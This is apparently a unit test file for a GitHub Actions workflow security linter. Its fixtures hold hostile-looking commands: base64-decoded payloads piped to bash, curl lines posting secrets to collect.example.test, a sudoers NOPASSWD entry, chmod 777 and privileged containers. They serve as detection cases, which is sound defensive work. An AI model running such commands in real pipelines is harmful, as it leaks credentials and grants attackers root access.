# Copyright (C) 2026 JuanenRac (Electro Hobby 3D) <electrohobby3d@gmail.com>
# GPL-3.0-or-later - see LICENSE
"""The flow rules of the workflow linter: every one finds its trap, leaves the safe spelling alone and is off until it is switched on."""
import sys
import time
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE / "src"))
sys.path.insert(0, str(HERE / "tests"))

import _testenv  # noqa: F401,E402
from github_actions_monitor.cli import lint_workflows as lw  # noqa: E402
from github_actions_monitor.security import lint_flow, lint_registry  # noqa: E402

SHA = "a" * 40
SECRET = "        env:\n          T: ${{ secrets.T }}\n"
HEAD_REF = "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
WRITE = "    runs-on: x\n    permissions:\n      contents: write\n"


def only(rule):
    rules = lw.settings(None)["rules"]
    for name in lw.RULES:
        rules[name]["enabled"] = name == rule
    return rules


def job(steps, on="[push]", head="    runs-on: ubuntu-latest\n"):
    return "name: t\non: " + on + "\njobs:\n  t:\n" + head + "    steps:\n" + steps


def step(command, on="[push]", extra=""):
    return job("      - run: " + command + "\n" + extra, on)


def uses(action, extra="", on="[push]"):
    return job("      - uses: " + action + "\n" + extra, on)


def block(*commands, on="[push]", extra=""):
    return job("      - run: |\n" + "".join("          " + c + "\n" for c in commands) + extra, on)


FORK_CHECKOUT = "      - uses: actions/checkout@v4\n" + HEAD_REF
UNTRUSTED_OUTPUT = "      - id: meta\n        run: echo \"t=${{ github.event.pull_request.title }}\" >> $GITHUB_OUTPUT\n"
TARGET = "[pull_request_target]"

# rule: (texts that must be found, texts that must not)
CASES = {
    "write_unused": ([job("      - uses: actions/checkout@v4\n      - run: npm test\n", head=WRITE)],
                     [job("      - run: git push\n", head=WRITE), job("      - uses: some/release@v1\n", head=WRITE), job("      - run: ./release.sh\n", head=WRITE), job("      - run: npm test\n")]),
    "static_publish_credential": ([step("npm publish", extra="        env:\n          NODE_AUTH_TOKEN: ${{ secrets.NPM }}\n"), uses("pypa/gh-action-pypi-publish@v1", "        with:\n          password: ${{ secrets.PYPI }}\n")],
                                  [uses("pypa/gh-action-pypi-publish@v1"), uses("docker/login-action@v3", "        with:\n          password: ${{ secrets.P }}\n")]),
    "unmasked_secret": ([step("echo a", extra="        env:\n          A: ${{ fromJSON(secrets.BLOB).user }}\n")], [step("echo a", extra="        env:\n          A: ${{ fromJSON(needs.a.outputs.m) }}\n")]),
    "obfuscated_code": ([step("echo aGk= | base64 -d | bash"), step('eval "$(echo aGk= | base64 --decode)"'), step("pwsh -enc " + "QQBB" * 8)], [step("base64 -d in.txt > out.bin"), step("echo e30= | base64 -d | python3 -c 'import sys'"), step("cat a | base64")]),
    "with_injection": ([uses("azure/cli@v2", "        with:\n          inlineScript: |\n            echo ${{ github.event.issue.title }}\n"), uses("nick-fields/retry@v3", "        with:\n          command: echo ${{ inputs.name }}\n")],
                       [uses("azure/cli@v2", "        with:\n          inlineScript: |\n            echo ok\n"), uses("a/b@v1", "        with:\n          name: ${{ inputs.name }}\n")]),
    "privilege_escalation": ([step("chmod -R 777 ."), step("chmod u+s tool"), step("docker run --privileged img"), step("echo 'x ALL=(ALL) NOPASSWD:ALL' | sudo tee /etc/sudoers.d/x"),
                              job("      - run: a\n", head="    runs-on: x\n    container:\n      image: a\n      options: --privileged\n")], [step("chmod +x tool"), step("sudo apt-get update"), step("chmod 755 a")]),
    "secret_egress": ([block("curl -X POST \\", "  -d \"$T\" https://collect.example.test/a", extra=SECRET), step('curl --data "${{ secrets.T }}" https://example.test')],
                      [step('curl -d "$T" https://api.github.com/x', extra=SECRET), step("curl -d a=1 https://example.test"), step("curl -sSf https://example.test/f", extra=SECRET)]),
    "fork_code_with_secrets": ([job(FORK_CHECKOUT + "      - run: a\n" + SECRET, TARGET)], [job(FORK_CHECKOUT + "      - run: a\n" + SECRET, "[pull_request]"), job("      - uses: actions/checkout@v4\n      - run: a\n" + SECRET, TARGET)]),
    "moving_pr_ref": ([uses("actions/checkout@v4", "        with:\n          ref: ${{ github.event.pull_request.head.ref }}\n", TARGET), uses("actions/checkout@v4", "        with:\n          ref: refs/pull/${{ github.event.issue.number }}/head\n", "[issue_comment]")],
                      [uses("actions/checkout@v4", HEAD_REF, TARGET), uses("actions/checkout@v4", "        with:\n          ref: ${{ github.head_ref }}\n")]),
    "no_concurrency": ([step("npm publish")], [step("npm publish") + "concurrency: release\n", step("npm test")]),
    "deprecated_runner_syntax": ([step('echo "::set-output name=a::1"'), "env:\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: true\n" + step("a")], [step('echo "a=1" >> $GITHUB_OUTPUT'), step('echo "::group::x"')]),
    "adhoc_install": ([step("pip install requests"), step("npx -y cowsay"), step("go install example.test/x@latest"), step("cargo install ripgrep"), step("gem install rake")],
                      [step("pip install -r requirements.txt"), step("pip install requests==2.0.0"), step("python -m pip install --upgrade pip"), step("pip install ."), step("npx -y cowsay@1.5.0"), step("cargo install ripgrep --locked"),
                       step("gem install rake -v 13.0.0")]),
    "tainted_output": ([job(UNTRUSTED_OUTPUT + "      - run: echo ${{ steps.meta.outputs.t }}\n")], [job(UNTRUSTED_OUTPUT + "      - run: echo \"$T\"\n        env:\n          T: ${{ steps.meta.outputs.t }}\n"),
                                                                                                  job("      - id: meta\n        run: echo t=1 >> $GITHUB_OUTPUT\n      - run: echo ${{ steps.meta.outputs.t }}\n")]),
    "build_of_fork_code": ([job(FORK_CHECKOUT + "      - run: npm ci\n", TARGET), job(FORK_CHECKOUT + "      - run: make\n", "[workflow_run]")], [job(FORK_CHECKOUT + "      - run: npm ci\n", "[pull_request]"), job(FORK_CHECKOUT + "      - run: echo ok\n", TARGET)]),
    "mutable_remote_code": ([step("curl -o i.sh https://raw.githubusercontent.com/o/r/main/i.sh"), step("wget https://github.com/o/r/releases/latest/download/t.tgz")],
                            [step("curl -o i.sh https://raw.githubusercontent.com/o/r/" + SHA + "/i.sh"), step("wget https://github.com/o/r/releases/download/v1.0.0/t.tgz")]),
    "unsigned_release": ([step("gh release create v1 a.zip"), uses("softprops/action-gh-release@v2")], [job("      - uses: actions/attest-build-provenance@v2\n      - run: gh release create v1 a.zip\n"), step("gh release view v1")]),
    "app_key_in_pr": ([uses("actions/create-github-app-token@v2", "        with:\n          private-key: ${{ secrets.APP }}\n", "[pull_request]")], [uses("actions/create-github-app-token@v2", "        with:\n          private-key: ${{ secrets.APP }}\n")]),
    "sha_without_version": ([uses("a/b@" + SHA), uses("a/b@" + SHA + " # pinned")], [uses("a/b@" + SHA + " # v1.2.3"), uses("a/b@v1"), uses("./local")]),
    "broad_trigger": ([step("a", "\n  workflow_run:\n    workflows: [CI]"), step("a", "[issue_comment]")], [step("a", "\n  workflow_run:\n    workflows: [CI]\n    branches: [main]"), step("a", "\n  issue_comment:\n    types: [created]"), step("a"), "# issue_comment\n" + step("a")]),
}


class Flow(unittest.TestCase):
    def test_every_rule_has_cases_and_is_registered_as_optional(self):
        self.assertEqual(set(CASES), set(lint_flow.RULES))
        for rule in lint_flow.RULES:
            self.assertIn(rule, lw.OPTIONAL)
            self.assertIn(lint_registry.category(rule), lint_registry.CATEGORIES)
            self.assertLessEqual(len(rule), 30)      # the longest name a pattern of lint.ignore can give

    def test_each_trap_is_found_and_each_safe_spelling_is_left_alone(self):
        for rule, (bad, good) in CASES.items():
            for index, text in enumerate(bad):
                found = lw.lint_text(text, "ci.yml", only(rule))
                self.assertTrue(found, (rule, "missed", index))
                self.assertEqual({f["rule"] for f in found}, {rule})
                self.assertTrue(all(f["expected"] and f["fingerprint"] for f in found), rule)
            for index, text in enumerate(good):
                self.assertEqual(lw.lint_text(text, "ci.yml", only(rule)), [], (rule, "false alarm", index))

    def test_nothing_new_is_reported_with_the_default_settings(self):
        for rule, (bad, _good) in CASES.items():
            for text in bad:
                self.assertFalse([f for f in lw.lint_text(text) if f["rule"] in lint_flow.RULES], rule)

    def test_a_failure_hidden_with_echo_or_set_plus_e_is_found(self):
        for text in (step('make test || echo "failed"'), block("set +e", "make test")):
            self.assertEqual([f["rule"] for f in lw.lint_text(text, "ci.yml", only("masked_failure"))], ["masked_failure"])
        for text in (step('make test || echo "failed" && exit 1'), block("set +e", "make test", "code=$?")):
            self.assertEqual(lw.lint_text(text, "ci.yml", only("masked_failure")), [])

    def test_the_guide_names_every_flow_rule_in_the_eight_languages(self):
        for suffix in ("", "_spa", "_deu", "_fra", "_ita", "_jpn", "_zho", "_por"):
            text = (HERE / "docs" / f"CONSOLE_TOOLS{suffix}.md").read_text(encoding="utf-8")
            for rule in lint_flow.RULES:
                self.assertIn(f"`lint.rules.{rule}.enabled`", text, (suffix, rule))

    def test_a_hostile_file_does_not_hold_the_linter(self):
        rules = lw.settings(None)["rules"]
        for name in lw.RULES:
            rules[name]["enabled"] = True
        pieces = ("curl -d ", "pip install ", "chmod -R ", "base64 -d | ", "https://raw.githubusercontent.com/a/", "|| echo ", "eval $(", "pwsh -e ", "https://a@", "# 1.1.1.")
        lines = ["      - run: " + piece * 300 for piece in pieces]
        lines += ["        env:", "          T: ${{ secrets.T }}", "      - uses: a/b@" + SHA + " #" * 1500]
        text = "on: [pull_request_target]\njobs:\n  t:\n    steps:\n" + "\n".join(lines * 30) + "\n" + "      - run: |\n" + "          curl -d x \\\n" * 4000
        started = time.monotonic()
        lw.lint_text(text, "ci.yml", rules)
        self.assertLess(time.monotonic() - started, 30)


class OtherTools(unittest.TestCase):
    def test_the_version_comment_of_another_tool_counts(self):
        rules = lw.settings(None)["rules"]
        rules["sha_without_version"]["enabled"] = True
        head = "on: [push]\njobs:\n  t:\n    runs-on: x\n    steps:\n      - uses: a/b@" + "a" * 40
        for note in (" # ratchet:a/b@v3", " # pin@release", " # tag=stable", " # frizbee: main", " # v1.2.3"):
            self.assertEqual([f for f in lw.lint_text(head + note + "\n", rules=rules) if f["rule"] == "sha_without_version"], [], note)
        for note in ("", " # pinned", " # ratchet:exclude"):
            self.assertEqual(len([f for f in lw.lint_text(head + note + "\n", rules=rules) if f["rule"] == "sha_without_version"]), 1, note)


if __name__ == "__main__":
    unittest.main()
